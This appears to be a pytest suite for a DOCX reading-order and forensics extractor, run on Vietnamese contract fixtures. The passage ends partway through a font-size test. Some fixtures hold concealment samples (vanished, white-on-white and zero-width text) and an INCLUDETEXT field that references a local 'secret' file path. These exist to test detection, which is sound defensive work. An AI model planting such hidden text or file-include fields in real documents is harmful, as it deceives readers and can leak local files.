"""Comprehensive unit tests for OOXML (.docx) reading-order extraction and XML forensics."""

from __future__ import annotations

import io
import pickle
import zipfile
from typing import Any

import pytest

import pdf_checker.docx_extractor as docx_extractor
from pdf_checker.docx_extractor import (
    DocxExtractionResult,
    NumberingResolver,
    _normalize_bullet_text,
    extract_docx_document,
    get_unsafe_conversion_reasons,
)
from pdf_checker.models import (
    AnomalyType,
    DocumentSide,
    ExtractionMethod,
    RiskLevel,
    WorkBudget,
)
from pdf_checker.security import PdfSecurityError

W_NS = "http://schemas.openxmlformats.org/wordprocessingml/2006/main"
R_NS = "http://schemas.openxmlformats.org/officeDocument/2006/relationships"
MC_NS = "http://schemas.openxmlformats.org/markup-compatibility/2006"
WPS_NS = "http://schemas.microsoft.com/office/word/2010/wordprocessingShape"
V_NS = "urn:schemas-microsoft-com:vml"
O_NS = "urn:schemas-microsoft-com:office:office"
REL_NS = "http://schemas.openxmlformats.org/package/2006/relationships"
CT_NS = "http://schemas.openxmlformats.org/package/2006/content-types"

DEFAULT_CONTENT_TYPES = f"""<?xml version="1.0" encoding="UTF-8"?>
<Types xmlns="{CT_NS}">
  <Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
  <Default Extension="xml" ContentType="application/xml"/>
  <Default Extension="png" ContentType="image/png"/>
  <Override PartName="/word/document.xml"
            ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/>
</Types>
"""

DEFAULT_ROOT_RELS = f"""<?xml version="1.0" encoding="UTF-8"?>
<Relationships xmlns="{REL_NS}">
  <Relationship Id="rId1"
                Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument"
                Target="word/document.xml"/>
</Relationships>
"""


def _wrap_document(body_inner: str, *, extra_doc_inner: str = "") -> str:
    return (
        '<?xml version="1.0" encoding="UTF-8"?>'
        f'<w:document xmlns:w="{W_NS}" xmlns:r="{R_NS}" xmlns:mc="{MC_NS}" '
        f'xmlns:wps="{WPS_NS}" xmlns:v="{V_NS}" xmlns:o="{O_NS}">'
        f"{extra_doc_inner}"
        f"<w:body>{body_inner}</w:body>"
        "</w:document>"
    )


def _build_docx(
    body_inner: str = "",
    *,
    extra_parts: dict[str, str | bytes] | None = None,
    doc_rels: list[tuple[str, str, str, str]] | None = None,
    content_types: str | None = None,
    extra_doc_inner: str = "",
) -> bytes:
    """Build a valid in-memory .docx ZIP archive from OOXML fragments."""
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, mode="w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("[Content_Types].xml", content_types or DEFAULT_CONTENT_TYPES)
        zf.writestr("_rels/.rels", DEFAULT_ROOT_RELS)
        zf.writestr("word/document.xml", _wrap_document(body_inner, extra_doc_inner=extra_doc_inner))

        if doc_rels:
            rel_items = []
            for rel_id, rel_type, target, mode in doc_rels:
                mode_attr = f' TargetMode="{mode}"' if mode else ""
                rel_items.append(
                    f'<Relationship Id="{rel_id}" Type="{rel_type}" Target="{target}"{mode_attr}/>'
                )
            rels_xml = (
                '<?xml version="1.0" encoding="UTF-8"?>'
                f'<Relationships xmlns="{REL_NS}">{"".join(rel_items)}</Relationships>'
            )
            zf.writestr("word/_rels/document.xml.rels", rels_xml)

        if extra_parts:
            for path, payload in extra_parts.items():
                zf.writestr(path, payload)

    return buf.getvalue()


class TestCleanDocumentAndReadingOrder:
    def test_clean_contract_reading_order_sdt_breaks_and_pickle_roundtrip(self) -> None:
        body = """
        <w:p><w:r><w:t>HỢP ĐỒNG MUA BÁN</w:t></w:r></w:p>
        <w:sdt>
          <w:sdtContent>
            <w:p>
              <w:r><w:t>Điều 1:</w:t><w:tab/><w:t>Giá trị 500</w:t><w:noBreakHyphen/><w:t>000 VNĐ</w:t><w:br/><w:t>Hạn thanh toán: 15 ngày.</w:t></w:r>
            </w:p>
          </w:sdtContent>
        </w:sdt>
        """
        docx_bytes = _build_docx(body)
        result = extract_docx_document(docx_bytes, filename="hop_dong.docx")

        assert isinstance(result, DocxExtractionResult)
        doc = result.document
        assert doc.filename == "hop_dong.docx"
        assert doc.source_format == "docx"
        assert doc.page_count == 1
        assert len(doc.pages) == 1
        assert doc.pages[0].extraction_method == ExtractionMethod.DIGITAL
        assert doc.incomplete is False
        assert doc.hidden_text_incomplete is False
        assert doc.link_inspection_complete is True
        assert doc.interactive_content == []
        assert result.anomalies == []
        assert result.has_page_number_field is False
        assert result.external_links == []

        expected_raw = "HỢP ĐỒNG MUA BÁN\nĐiều 1:\tGiá trị 500-000 VNĐ\nHạn thanh toán: 15 ngày."
        assert doc.pages[0].raw_text == expected_raw
        assert "HỢP ĐỒNG MUA BÁN Điều 1: Giá trị 500-000 VNĐ Hạn thanh toán: 15 ngày." == doc.pages[0].normalized_text

        # Must survive pickle serialization for PdfWorker spawn transport.
        restored = pickle.loads(pickle.dumps(result))
        assert restored == result

    def test_empty_docx_returns_empty_extraction_method(self) -> None:
        docx_bytes = _build_docx("<w:p><w:r><w:t>   </w:t></w:r></w:p>")
        result = extract_docx_document(docx_bytes, filename="empty.docx")
        assert result.document.pages[0].extraction_method == ExtractionMethod.EMPTY
        assert result.document.pages[0].raw_text == ""
        assert result.anomalies == []


class TestTablesAndMergedCells:
    def test_gridspan_vmerge_and_nested_table_reading_order(self) -> None:
        body = """
        <w:p><w:r><w:t>Trước bảng</w:t></w:r></w:p>
        <w:tbl>
          <w:tr>
            <w:tc>
              <w:tcPr><w:gridSpan w:val="3"/></w:tcPr>
              <w:p><w:r><w:t>BẢNG GIÁ DỊCH VỤ</w:t></w:r></w:p>
            </w:tc>
          </w:tr>
          <w:tr>
            <w:tc>
              <w:tcPr><w:vMerge w:val="restart"/></w:tcPr>
              <w:p><w:r><w:t>Nhóm A</w:t></w:r></w:p>
            </w:tc>
            <w:tc><w:p><w:r><w:t>Hạng mục 1</w:t></w:r></w:p></w:tc>
            <w:tc><w:p><w:r><w:t>10.000.000</w:t></w:r></w:p></w:tc>
          </w:tr>
          <w:tr>
            <w:tc>
              <w:tcPr><w:vMerge/></w:tcPr>
              <w:p/>
            </w:tc>
            <w:tc>
              <w:p><w:r><w:t>Hạng mục 2</w:t></w:r></w:p>
              <w:tbl>
                <w:tr>
                  <w:tc><w:p><w:r><w:t>Chi tiết con 2.1</w:t></w:r></w:p></w:tc>
                  <w:tc><w:p><w:r><w:t>5.000.000</w:t></w:r></w:p></w:tc>
                </w:tr>
              </w:tbl>
            </w:tc>
            <w:tc><w:p><w:r><w:t>20.000.000</w:t></w:r></w:p></w:tc>
          </w:tr>
        </w:tbl>
        <w:p><w:r><w:t>Sau bảng</w:t></w:r></w:p>
        """
        result = extract_docx_document(_build_docx(body))
        raw = result.document.pages[0].raw_text
        lines = raw.splitlines()
        assert lines[0] == "Trước bảng"
        assert lines[1] == "BẢNG GIÁ DỊCH VỤ"
        assert lines[2] == "Nhóm A\tHạng mục 1\t10.000.000"
        # Empty vMerge continuation cell is skipped (no leading empty tab).
        assert "Hạng mục 2" in raw
        assert "Chi tiết con 2.1\t5.000.000" in raw
        assert not any(line.startswith("\t") for line in lines)
        assert lines[-1] == "Sau bảng"
        assert result.anomalies == []

    def test_hidden_text_inside_vmerge_continuation_cell_still_flagged(self) -> None:
        body = """
        <w:tbl>
          <w:tr>
            <w:tc>
              <w:tcPr><w:vMerge w:val="restart"/></w:tcPr>
              <w:p><w:r><w:t>Cột 1</w:t></w:r></w:p>
            </w:tc>
          </w:tr>
          <w:tr>
            <w:tc>
              <w:tcPr><w:vMerge/></w:tcPr>
              <w:p><w:r><w:rPr><w:vanish/></w:rPr><w:t>Điều khoản giấu trong ô gộp</w:t></w:r></w:p>
            </w:tc>
          </w:tr>
        </w:tbl>
        """
        result = extract_docx_document(_build_docx(body))
        assert "Điều khoản giấu trong ô gộp" not in result.document.pages[0].raw_text
        vanished = [a for a in result.anomalies if a.anomaly_type == AnomalyType.DOCX_VANISHED_TEXT]
        assert len(vanished) == 1
        assert vanished[0].risk_level == RiskLevel.CRITICAL


class TestAlternateContentTextBoxes:
    def test_mc_choice_extracted_once_without_duplicating_mc_fallback(self) -> None:
        body = """
        <w:p>
          <w:r><w:t>Đoạn mở đầu.</w:t></w:r>
          <w:r>
            <mc:AlternateContent>
              <mc:Choice Requires="wps">
                <w:drawing>
                  <wps:wsp>
                    <wps:txbx>
                      <w:txbxContent>
                        <w:p><w:r><w:t>Nội dung khung văn bản duy nhất</w:t></w:r></w:p>
                      </w:txbxContent>
                    </wps:txbx>
                  </wps:wsp>
                </w:drawing>
              </mc:Choice>
              <mc:Fallback>
                <w:pict>
                  <v:shape>
                    <v:textbox>
                      <w:txbxContent>
                        <w:p><w:r><w:t>Nội dung khung văn bản duy nhất</w:t></w:r></w:p>
                      </w:txbxContent>
                    </v:textbox>
                  </v:shape>
                </w:pict>
              </mc:Fallback>
            </mc:AlternateContent>
          </w:r>
        </w:p>
        """
        result = extract_docx_document(_build_docx(body))
        raw = result.document.pages[0].raw_text
        assert raw.count("Nội dung khung văn bản duy nhất") == 1
        assert "Đoạn mở đầu." in raw
        assert result.anomalies == []

    def test_mc_fallback_used_when_no_choice_present(self) -> None:
        body = """
        <w:p>
          <w:r>
            <mc:AlternateContent>
              <mc:Fallback>
                <w:pict>
                  <v:shape>
                    <v:textbox>
                      <w:txbxContent>
                        <w:p><w:r><w:t>Text box fallback only</w:t></w:r></w:p>
                      </w:txbxContent>
                    </v:textbox>
                  </v:shape>
                </w:pict>
              </mc:Fallback>
            </mc:AlternateContent>
          </w:r>
        </w:p>
        """
        result = extract_docx_document(_build_docx(body))
        assert "Text box fallback only" in result.document.pages[0].raw_text

    def test_forensics_runs_inside_textbox(self) -> None:
        body = """
        <w:p>
          <w:r>
            <mc:AlternateContent>
              <mc:Choice Requires="wps">
                <w:drawing>
                  <wps:txbx>
                    <w:txbxContent>
                      <w:p>
                        <w:r><w:rPr><w:color w:val="FFFFFF"/></w:rPr><w:t>Chữ trắng trong textbox</w:t></w:r>
                      </w:p>
                    </w:txbxContent>
                  </wps:txbx>
                </w:drawing>
              </mc:Choice>
              <mc:Fallback>
                <w:pict>
                  <v:textbox>
                    <w:txbxContent>
                      <w:p>
                        <w:r><w:rPr><w:color w:val="FFFFFF"/></w:rPr><w:t>Chữ trắng trong textbox</w:t></w:r>
                      </w:p>
                    </w:txbxContent>
                  </v:textbox>
                </w:pict>
              </mc:Fallback>
            </mc:AlternateContent>
          </w:r>
        </w:p>
        """
        result = extract_docx_document(_build_docx(body))
        white = [a for a in result.anomalies if a.anomaly_type == AnomalyType.WHITE_OR_CAMOUFLAGED_TEXT]
        assert len(white) == 1
        assert "Chữ trắng trong textbox" in white[0].snippet


class TestNumberingResolverAndLists:
    def test_multilevel_decimal_roman_letter_bullet_pua_and_override(self) -> None:
        numbering_xml = f"""<?xml version="1.0" encoding="UTF-8"?>
        <w:numbering xmlns:w="{W_NS}">
          <w:abstractNum w:abstractNumId="0">
            <w:lvl w:ilvl="0">
              <w:start w:val="1"/>
              <w:numFmt w:val="decimal"/>
              <w:lvlText w:val="Điều %1."/>
            </w:lvl>
            <w:lvl w:ilvl="1">
              <w:start w:val="1"/>
              <w:numFmt w:val="decimal"/>
              <w:lvlText w:val="%1.%2."/>
            </w:lvl>
            <w:lvl w:ilvl="2">
              <w:start w:val="1"/>
              <w:numFmt w:val="lowerLetter"/>
              <w:lvlText w:val="%3)"/>
            </w:lvl>
          </w:abstractNum>
          <w:abstractNum w:abstractNumId="1">
            <w:lvl w:ilvl="0">
              <w:start w:val="1"/>
              <w:numFmt w:val="upperRoman"/>
              <w:lvlText w:val="%1."/>
            </w:lvl>
            <w:lvl w:ilvl="1">
              <w:start w:val="1"/>
              <w:numFmt w:val="lowerRoman"/>
              <w:lvlText w:val="(%2)"/>
            </w:lvl>
            <w:lvl w:ilvl="2">
              <w:start w:val="1"/>
              <w:numFmt w:val="upperLetter"/>
              <w:lvlText w:val="%3."/>
            </w:lvl>
          </w:abstractNum>
          <w:abstractNum w:abstractNumId="2">
            <w:lvl w:ilvl="0">
              <w:numFmt w:val="bullet"/>
              <w:lvlText w:val="&#xF0B7;"/>
            </w:lvl>
          </w:abstractNum>
          <w:num w:numId="1"><w:abstractNumId w:val="0"/></w:num>
          <w:num w:numId="2">
            <w:abstractNumId w:val="0"/>
            <w:lvlOverride w:ilvl="0"><w:startOverride w:val="5"/></w:lvlOverride>
          </w:num>
          <w:num w:numId="3"><w:abstractNumId w:val="1"/></w:num>
          <w:num w:numId="4"><w:abstractNumId w:val="2"/></w:num>
        </w:numbering>
        """
        styles_xml = f"""<?xml version="1.0" encoding="UTF-8"?>
        <w:styles xmlns:w="{W_NS}">
          <w:style w:type="paragraph" w:styleId="ClauseHeading">
            <w:pPr><w:numPr><w:ilvl w:val="0"/><w:numId w:val="1"/></w:numPr></w:pPr>
          </w:style>
        </w:styles>
        """
        body = """
        <w:p><w:pPr><w:pStyle w:val="ClauseHeading"/></w:pPr><w:r><w:t>Phạm vi</w:t></w:r></w:p>
        <w:p><w:pPr><w:numPr><w:ilvl w:val="1"/><w:numId w:val="1"/></w:numPr></w:pPr><w:r><w:t>Khoản một</w:t></w:r></w:p>
        <w:p><w:pPr><w:numPr><w:ilvl w:val="2"/><w:numId w:val="1"/></w:numPr></w:pPr><w:r><w:t>Điểm a</w:t></w:r></w:p>
        <w:p><w:pPr><w:numPr><w:ilvl w:val="2"/><w:numId w:val="1"/></w:numPr></w:pPr><w:r><w:t>Điểm b</w:t></w:r></w:p>
        <w:p><w:pPr><w:pStyle w:val="ClauseHeading"/></w:pPr><w:r><w:t>Thanh toán</w:t></w:r></w:p>
        <w:p><w:pPr><w:numPr><w:ilvl w:val="1"/><w:numId w:val="1"/></w:numPr></w:pPr><w:r><w:t>Khoản reset</w:t></w:r></w:p>
        <w:p><w:pPr><w:pStyle w:val="ClauseHeading"/><w:numPr><w:numId w:val="0"/></w:numPr></w:pPr><w:r><w:t>Tắt đánh số</w:t></w:r></w:p>
        <w:p><w:pPr><w:numPr><w:ilvl w:val="0"/><w:numId w:val="2"/></w:numPr></w:pPr><w:r><w:t>Bắt đầu từ 5</w:t></w:r></w:p>
        <w:p><w:pPr><w:numPr><w:ilvl w:val="0"/><w:numId w:val="3"/></w:numPr></w:pPr><w:r><w:t>La Mã lớn</w:t></w:r></w:p>
        <w:p><w:pPr><w:numPr><w:ilvl w:val="1"/><w:numId w:val="3"/></w:numPr></w:pPr><w:r><w:t>La Mã nhỏ 1</w:t></w:r></w:p>
        <w:p><w:pPr><w:numPr><w:ilvl w:val="1"/><w:numId w:val="3"/></w:numPr></w:pPr><w:r><w:t>La Mã nhỏ 2</w:t></w:r></w:p>
        <w:p><w:pPr><w:numPr><w:ilvl w:val="2"/><w:numId w:val="3"/></w:numPr></w:pPr><w:r><w:t>Chữ hoa</w:t></w:r></w:p>
        <w:p><w:pPr><w:numPr><w:ilvl w:val="0"/><w:numId w:val="4"/></w:numPr></w:pPr><w:r><w:t>Gạch đầu dòng chuẩn hóa</w:t></w:r></w:p>
        """
        docx_bytes = _build_docx(
            body,
            extra_parts={
                "word/numbering.xml": numbering_xml,
                "word/styles.xml": styles_xml,
            },
            doc_rels=[
                ("rId1", "http://schemas.openxmlformats.org/officeDocument/2006/relationships/numbering", "numbering.xml", ""),
                ("rId2", "http://schemas.openxmlformats.org/officeDocument/2006/relationships/styles", "styles.xml", ""),
            ],
        )
        result = extract_docx_document(docx_bytes)
        lines = result.document.pages[0].raw_text.splitlines()
        assert lines == [
            "Điều 1. Phạm vi",
            "1.1. Khoản một",
            "a) Điểm a",
            "b) Điểm b",
            "Điều 2. Thanh toán",
            "2.1. Khoản reset",
            "Tắt đánh số",
            "Điều 5. Bắt đầu từ 5",
            "I. La Mã lớn",
            "(i) La Mã nhỏ 1",
            "(ii) La Mã nhỏ 2",
            "A. Chữ hoa",
            "• Gạch đầu dòng chuẩn hóa",
        ]
        assert result.anomalies == []

    def test_numbering_resolver_empty_safe(self) -> None:
        resolver = NumberingResolver(None)
        assert resolver.next_prefix("1", 0) == ""
        assert resolver.next_prefix("0", 0) == ""

    def test_pua_symbol_minus_bullet_normalized_to_minus_while_round_bullets_remain_bullet(
        self,
    ) -> None:
        assert _normalize_bullet_text("\uf02d") == "\u2212"
        assert _normalize_bullet_text("\uf02d") != "•"
        assert _normalize_bullet_text("\uf0b7") == "•"
        assert _normalize_bullet_text("\uf0a7") == "•"

        numbering_xml = f"""<?xml version="1.0" encoding="UTF-8"?>
        <w:numbering xmlns:w="{W_NS}">
          <w:abstractNum w:abstractNumId="10">
            <w:lvl w:ilvl="0">
              <w:numFmt w:val="bullet"/>
              <w:lvlText w:val="&#xF02D;"/>
            </w:lvl>
          </w:abstractNum>
          <w:abstractNum w:abstractNumId="11">
            <w:lvl w:ilvl="0">
              <w:numFmt w:val="bullet"/>
              <w:lvlText w:val="&#xF0B7;"/>
            </w:lvl>
          </w:abstractNum>
          <w:abstractNum w:abstractNumId="12">
            <w:lvl w:ilvl="0">
              <w:numFmt w:val="bullet"/>
              <w:lvlText w:val="&#xF0A7;"/>
            </w:lvl>
          </w:abstractNum>
          <w:num w:numId="10"><w:abstractNumId w:val="10"/></w:num>
          <w:num w:numId="11"><w:abstractNumId w:val="11"/></w:num>
          <w:num w:numId="12"><w:abstractNumId w:val="12"/></w:num>
        </w:numbering>
        """
        body = """
        <w:p><w:pPr><w:numPr><w:ilvl w:val="0"/><w:numId w:val="10"/></w:numPr></w:pPr><w:r><w:t>Gạch đầu dòng Symbol minus</w:t></w:r></w:p>
        <w:p><w:pPr><w:numPr><w:ilvl w:val="0"/><w:numId w:val="11"/></w:numPr></w:pPr><w:r><w:t>Bullet tròn Symbol</w:t></w:r></w:p>
        <w:p><w:pPr><w:numPr><w:ilvl w:val="0"/><w:numId w:val="12"/></w:numPr></w:pPr><w:r><w:t>Bullet vuông Wingdings</w:t></w:r></w:p>
        """
        docx_bytes = _build_docx(
            body,
            extra_parts={"word/numbering.xml": numbering_xml},
            doc_rels=[
                ("rId1", "http://schemas.openxmlformats.org/officeDocument/2006/relationships/numbering", "numbering.xml", ""),
            ],
        )
        result = extract_docx_document(docx_bytes)
        lines = result.document.pages[0].raw_text.splitlines()
        assert lines == [
            "\u2212 Gạch đầu dòng Symbol minus",
            "• Bullet tròn Symbol",
            "• Bullet vuông Wingdings",
        ]
        assert result.anomalies == []


class TestFieldsHeadersFootersFootnotes:
    def test_complex_field_instrtext_filtered_and_hyperlink_extracted(self) -> None:
        body = """
        <w:p>
          <w:r><w:t>Xem thêm tại </w:t></w:r>
          <w:r><w:fldChar w:fldCharType="begin"/></w:r>
          <w:r><w:instrText xml:space="preserve"> HYPERLINK "https://contract.example.com/terms" </w:instrText></w:r>
          <w:r><w:fldChar w:fldCharType="separate"/></w:r>
          <w:r><w:t>Trang điều khoản</w:t></w:r>
          <w:r><w:fldChar w:fldCharType="end"/></w:r>
          <w:r><w:t>.</w:t></w:r>
        </w:p>
        <w:p>
          <w:fldSimple w:instr='HYPERLINK "https://portal.example.org/sign"'>
            <w:r><w:t>Cổng ký điện tử</w:t></w:r>
          </w:fldSimple>
        </w:p>
        <w:p>
          <w:r><w:fldChar w:fldCharType="begin"/></w:r>
          <w:r><w:instrText> INCLUDETEXT "C:\\secret\\clause.docx" </w:instrText></w:r>
          <w:r><w:fldChar w:fldCharType="separate"/></w:r>
          <w:r><w:t>Nội dung nhúng</w:t></w:r>
          <w:r><w:fldChar w:fldCharType="end"/></w:r>
        </w:p>
        """
        result = extract_docx_document(_build_docx(body))
        raw = result.document.pages[0].raw_text
        assert "HYPERLINK" not in raw
        assert "INCLUDETEXT" not in raw
        assert "Xem thêm tại Trang điều khoản." in raw
        assert "Cổng ký điện tử" in raw
        assert "Nội dung nhúng" in raw

        assert result.external_links == [
            "https://contract.example.com/terms",
            "https://portal.example.org/sign",
        ]
        assert len(result.document.pages[0].links) == 2
        assert any("INCLUDETEXT" in flag for flag in result.document.interactive_content)
        assert any("INCLUDETEXT" in w for w in result.document.warnings)

    def test_headers_footers_separated_page_fields_filtered_and_forensics_kept(self) -> None:
        header_xml = f"""<?xml version="1.0" encoding="UTF-8"?>
        <w:hdr xmlns:w="{W_NS}" xmlns:r="{R_NS}">
          <w:p><w:r><w:t>CÔNG TY TNHH MINH AN - BẢN MẬT</w:t></w:r></w:p>
          <w:p><w:r><w:rPr><w:vanish/></w:rPr><w:t>Lén giấu trong tiêu đề đầu trang</w:t></w:r></w:p>
          <w:p><w:hyperlink r:id="rHdr1"><w:r><w:t>Website</w:t></w:r></w:hyperlink></w:p>
        </w:hdr>
        """
        header_rels = f"""<?xml version="1.0" encoding="UTF-8"?>
        <Relationships xmlns="{REL_NS}">
          <Relationship Id="rHdr1"
                        Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink"
                        Target="https://header.example.com"
                        TargetMode="External"/>
        </Relationships>
        """
        footer_xml = f"""<?xml version="1.0" encoding="UTF-8"?>
        <w:ftr xmlns:w="{W_NS}">
          <w:p>
            <w:fldSimple w:instr=" PAGE "><w:r><w:t>1</w:t></w:r></w:fldSimple>
            <w:r><w:t> / </w:t></w:r>
            <w:r><w:fldChar w:fldCharType="begin"/></w:r>
            <w:r><w:instrText> NUMPAGES </w:instrText></w:r>
            <w:r><w:fldChar w:fldCharType="separate"/></w:r>
            <w:r><w:t>5</w:t></w:r>
            <w:r><w:fldChar w:fldCharType="end"/></w:r>
          </w:p>
          <w:p><w:r><w:t>Mã hợp đồng: HD\u200b2026</w:t></w:r></w:p>
        </w:ftr>
        """
        body = "<w:p><w:r><w:t>Nội dung chính hợp đồng.</w:t></w:r></w:p>"
        docx_bytes = _build_docx(
            body,
            extra_parts={
                "word/header1.xml": header_xml,
                "word/_rels/header1.xml.rels": header_rels,
                "word/footer1.xml": footer_xml,
            },
            doc_rels=[
                ("rId1", "http://schemas.openxmlformats.org/officeDocument/2006/relationships/header", "header1.xml", ""),
                ("rId2", "http://schemas.openxmlformats.org/officeDocument/2006/relationships/footer", "footer1.xml", ""),
            ],
        )
        result = extract_docx_document(docx_bytes)
        assert result.document.pages[0].raw_text == "Nội dung chính hợp đồng."
        assert result.has_page_number_field is True
        # Pure PAGE / NUMPAGES line ("1 / 5" -> "/") must NOT pollute docx_headers_footers.
        assert "CÔNG TY TNHH MINH AN - BẢN MẬT" in result.document.docx_headers_footers
        assert "Website" in result.document.docx_headers_footers
        assert "Mã hợp đồng: HD2026" in result.document.docx_headers_footers
        assert "/" not in result.document.docx_headers_footers
        assert "1" not in result.document.docx_headers_footers

        # External link + vanished text + invisible Unicode inside header/footer all caught!
        assert "https://header.example.com" in result.external_links
        types = {a.anomaly_type for a in result.anomalies}
        assert AnomalyType.DOCX_VANISHED_TEXT in types
        assert AnomalyType.INVISIBLE_UNICODE in types

    def test_footnotes_and_endnotes_skip_separators_and_extract_real_notes(self) -> None:
        footnotes_xml = f"""<?xml version="1.0" encoding="UTF-8"?>
        <w:footnotes xmlns:w="{W_NS}">
          <w:footnote w:type="separator" w:id="-1">
            <w:p><w:r><w:t>---SEPARATOR---</w:t></w:r></w:p>
          </w:footnote>
          <w:footnote w:type="continuationSeparator" w:id="0">
            <w:p><w:r><w:t>---CONT---</w:t></w:r></w:p>
          </w:footnote>
          <w:footnote w:id="1">
            <w:p><w:r><w:t>Chú thích 1: Thuế VAT chưa bao gồm.</w:t></w:r></w:p>
          </w:footnote>
        </w:footnotes>
        """
        endnotes_xml = f"""<?xml version="1.0" encoding="UTF-8"?>
        <w:endnotes xmlns:w="{W_NS}">
          <w:endnote w:type="separator" w:id="-1">
            <w:p><w:r><w:t>END-SEP</w:t></w:r></w:p>
          </w:endnote>
          <w:endnote w:id="1">
            <w:p><w:r><w:t>Ghi chú cuối: Hiệu lực từ ngày ký.</w:t></w:r></w:p>
          </w:endnote>
        </w:endnotes>
        """
        body = "<w:p><w:r><w:t>Thân văn bản.</w:t></w:r></w:p>"
        docx_bytes = _build_docx(
            body,
            extra_parts={
                "word/footnotes.xml": footnotes_xml,
                "word/endnotes.xml": endnotes_xml,
            },
            doc_rels=[
                ("rId1", "http://schemas.openxmlformats.org/officeDocument/2006/relationships/footnotes", "footnotes.xml", ""),
                ("rId2", "http://schemas.openxmlformats.org/officeDocument/2006/relationships/endnotes", "endnotes.xml", ""),
            ],
        )
        result = extract_docx_document(docx_bytes)
        raw = result.document.pages[0].raw_text
        assert "---SEPARATOR---" not in raw
        assert "---CONT---" not in raw
        assert "END-SEP" not in raw
        assert raw.splitlines() == [
            "Thân văn bản.",
            "Chú thích 1: Thuế VAT chưa bao gồm.",
            "Ghi chú cuối: Hiệu lực từ ngày ký.",
        ]


class TestDocxForensics:
    def test_vanish_webhidden_style_inheritance_override_and_paragraph_mark_exclusion(self) -> None:
        styles_xml = f"""<?xml version="1.0" encoding="UTF-8"?>
        <w:styles xmlns:w="{W_NS}">
          <w:style w:type="paragraph" w:styleId="BaseHidden">
            <w:rPr><w:vanish/></w:rPr>
          </w:style>
          <w:style w:type="paragraph" w:styleId="ChildHidden">
            <w:basedOn w:val="BaseHidden"/>
          </w:style>
          <w:style w:type="character" w:styleId="WebHiddenChar">
            <w:rPr><w:webHidden/></w:rPr>
          </w:style>
        </w:styles>
        """
        body = """
        <w:p>
          <w:pPr><w:rPr><w:vanish/></w:rPr></w:pPr>
          <w:r><w:t>Đoạn có paragraph mark vanish nhưng chữ vẫn hiển thị.</w:t></w:r>
        </w:p>
        <w:p>
          <w:r><w:t>Chữ bình thường. </w:t></w:r>
          <w:r><w:rPr><w:vanish/></w:rPr><w:t>Ẩn trực tiếp.</w:t></w:r>
          <w:r><w:rPr><w:rStyle w:val="WebHiddenChar"/></w:rPr><w:t>Ẩn webHidden qua style.</w:t></w:r>
        </w:p>
        <w:p>
          <w:pPr><w:pStyle w:val="ChildHidden"/></w:pPr>
          <w:r><w:t>Ẩn kế thừa từ paragraph style.</w:t></w:r>
          <w:r><w:rPr><w:vanish w:val="0"/></w:rPr><w:t>Ghi đè hiện lại bình thường.</w:t></w:r>
        </w:p>
        """
        docx_bytes = _build_docx(
            body,
            extra_parts={"word/styles.xml": styles_xml},
            doc_rels=[
                ("rId1", "http://schemas.openxmlformats.org/officeDocument/2006/relationships/styles", "styles.xml", ""),
            ],
        )
        result = extract_docx_document(docx_bytes)
        raw = result.document.pages[0].raw_text

        # Paragraph mark vanish MUST NOT hide visible runs or trigger anomaly.
        assert "Đoạn có paragraph mark vanish nhưng chữ vẫn hiển thị." in raw
        assert "Chữ bình thường." in raw
        assert "Ghi đè hiện lại bình thường." in raw

        # Vanished/webHidden runs MUST be excluded from visible text.
        assert "Ẩn trực tiếp." not in raw
        assert "Ẩn webHidden qua style." not in raw
        assert "Ẩn kế thừa từ paragraph style." not in raw

        vanished = [a for a in result.anomalies if a.anomaly_type == AnomalyType.DOCX_VANISHED_TEXT]
        assert len(vanished) == 2  # adjacent vanished runs in p2 coalesced + p3 inherited vanish
        assert all(a.risk_level == RiskLevel.CRITICAL for a in vanished)
        combined_snippets = " ".join(a.snippet for a in vanished)
        assert "Ẩn trực tiếp." in combined_snippets
        assert "Ẩn webHidden qua style." in combined_snippets
        assert "Ẩn kế thừa từ paragraph style." in combined_snippets
        assert "paragraph mark" not in combined_snippets

    def test_white_and_camouflaged_text_vs_legitimate_white_on_dark_shading(self) -> None:
        body = """
        <w:p>
          <w:r><w:rPr><w:color w:val="FFFFFF"/></w:rPr><w:t>Chữ trắng trên nền trắng mặc định</w:t></w:r>
        </w:p>
        <w:p>
          <w:r><w:rPr><w:color w:val="F4F4F4"/></w:rPr><w:t>Chữ gần trắng trên nền sáng</w:t></w:r>
        </w:p>
        <w:p>
          <w:pPr><w:shd w:val="clear" w:fill="D9E1F2"/></w:pPr>
          <w:r><w:rPr><w:color w:val="D8E0F0"/></w:rPr><w:t>Chữ xanh nhạt trùng nền xanh nhạt</w:t></w:r>
        </w:p>
        <w:p>
          <w:r><w:rPr><w:highlight w:val="yellow"/><w:color w:val="FDFD05"/></w:rPr><w:t>Chữ vàng trùng nền highlight vàng</w:t></w:r>
        </w:p>
        <w:tbl>
          <w:tr>
            <w:tc>
              <w:tcPr><w:shd w:val="clear" w:fill="1B365D"/></w:tcPr>
              <w:p><w:r><w:rPr><w:color w:val="FFFFFF"/></w:rPr><w:t>TIÊU ĐỀ TRẮNG NỀN XANH ĐẬM HỢP LỆ</w:t></w:r></w:p>
              <w:p><w:r><w:rPr><w:color w:val="auto"/></w:rPr><w:t>Chữ auto trên nền tối hợp lệ</w:t></w:r></w:p>
            </w:tc>
          </w:tr>
        </w:tbl>
        """
        result = extract_docx_document(_build_docx(body))
        white_anoms = [
            a for a in result.anomalies if a.anomaly_type == AnomalyType.WHITE_OR_CAMOUFLAGED_TEXT
        ]
        assert len(white_anoms) == 4
        assert all(a.risk_level == RiskLevel.CRITICAL for a in white_anoms)
        snippets = " | ".join(a.snippet for a in white_anoms)
        assert "Chữ trắng trên nền trắng mặc định" in snippets
        assert "Chữ gần trắng trên nền sáng" in snippets
        assert "Chữ xanh nhạt trùng nền xanh nhạt" in snippets
        assert "Chữ vàng trùng nền highlight vàng" in snippets
        assert "TIÊU ĐỀ TRẮNG NỀN XANH ĐẬM HỢP LỆ" not in snippets
        assert "Chữ auto trên nền tối hợp lệ" not in snippets

    def test_tiny_font_thresholds_under_2pt_high_and_2_to_4pt_medium(self) -> None:
        body = """
        <w:p><w:r><w:rPr><w:sz w:val="22"/></w:rPr><w:t>Cỡ 11pt bình thường</w:t></w:r></w:p>
        <w:p><w:r><w:rPr><w:sz w:val="8"/></w:rPr><w:t>Đúng 4pt không báo lỗi</w:t></w:r></w:p>
